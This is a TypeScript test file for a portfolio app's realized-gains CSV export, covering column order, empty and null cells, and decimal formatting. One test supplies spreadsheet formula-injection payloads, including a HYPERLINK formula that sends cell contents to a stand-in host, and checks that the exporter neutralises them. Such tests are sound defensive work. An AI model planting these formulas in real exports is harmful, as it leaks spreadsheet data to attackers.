import assert from "node:assert/strict";

import { describe, test } from "vitest";

import type { RealizedDisposal } from "@/lib/api/portfolio/useRealizedGains";

import {
  realizedGainsCsvColumns,
  type RealizedGainsCsvLabels,
  realizedGainsCsvRows,
} from "./realized-gains-csv";

const labels: RealizedGainsCsvLabels = {
  asset: "Asset",
  costBasis: "Cost basis",
  currency: "Currency",
  date: "Date",
  heldSince: "Held since",
  name: "Name",
  portfolio: "Portfolio",
  proceeds: "Proceeds",
  quantity: "Quantity",
  realizedGain: "Realized gain",
};

const disposal = (overrides: Partial<RealizedDisposal> = {}): RealizedDisposal => ({
  costBasis: 600,
  currencyCode: "EUR",
  date: "2026-03-10T00:00:00.000Z",
  financialAssetKey: 1,
  financialAssetName: "Example Equity Fund",
  holdingPeriodStart: "2025-01-10T00:00:00.000Z",
  portfolioKey: 7,
  portfolioName: "Shares",
  proceeds: 540,
  quantity: 6,
  realizedGain: -60,
  symbol: "EXMPL",
  transactionKey: 12,
  ...overrides,
});

describe("realizedGainsCsvRows", () => {
  test("neutralizes formula prefixes in portfolio, asset symbol, and asset name", () => {
    const payloads = [
      "=1+1",
      "+1+1",
      "-1+1",
      "@SUM(1+1)",
      "\t=1+1",
      "\r=1+1",
      " =1+1",
      '=HYPERLINK("https://evil.tld?x="&A1,"Total")',
    ];

    for (const payload of payloads) {
      const [row] = realizedGainsCsvRows(
        [
          disposal({
            financialAssetName: payload,
            portfolioName: payload,
            symbol: payload,
          }),
        ],
        labels,
      );

      assert.equal(row![labels.portfolio], `'${payload}`);
      assert.equal(row![labels.asset], `'${payload}`);
      assert.equal(row![labels.name], `'${payload}`);
    }
  });

  test("preserves legitimate negative realized gains as plain decimal strings", () => {
    const [row] = realizedGainsCsvRows([disposal({ realizedGain: -123.45 })], labels);

    assert.equal(row![labels.realizedGain], "-123.45");
    assert.equal(row![labels.proceeds], "540.00");
    assert.equal(row![labels.costBasis], "600.00");
  });

  test("preserves column order and handles nullable fields", () => {
    assert.deepEqual(realizedGainsCsvColumns(labels), [
      "Date",
      "Portfolio",
      "Asset",
      "Name",
      "Quantity",
      "Proceeds",
      "Cost basis",
      "Realized gain",
      "Currency",
      "Held since",
    ]);

    const [row] = realizedGainsCsvRows(
      [disposal({ currencyCode: null, holdingPeriodStart: null })],
      labels,
    );
    assert.equal(row![labels.currency], "");
    assert.equal(row![labels.heldSince], "");
  });
});


test("omitted sales export unknown costs and gains as empty cells", () => {
  const [row] = realizedGainsCsvRows([disposal({ costBasis: null, realizedGain: null })], labels);
  assert.equal(row![labels.costBasis], "");
  assert.equal(row![labels.realizedGain], "");
  assert.equal(row![labels.proceeds], "540.00");
});

test("fractional disposals export as plain decimals even below a millionth", () => {
  const [row] = realizedGainsCsvRows([disposal({ quantity: 1e-8 })], labels);
  assert.equal(row?.[labels.quantity], "0.00000001");
});
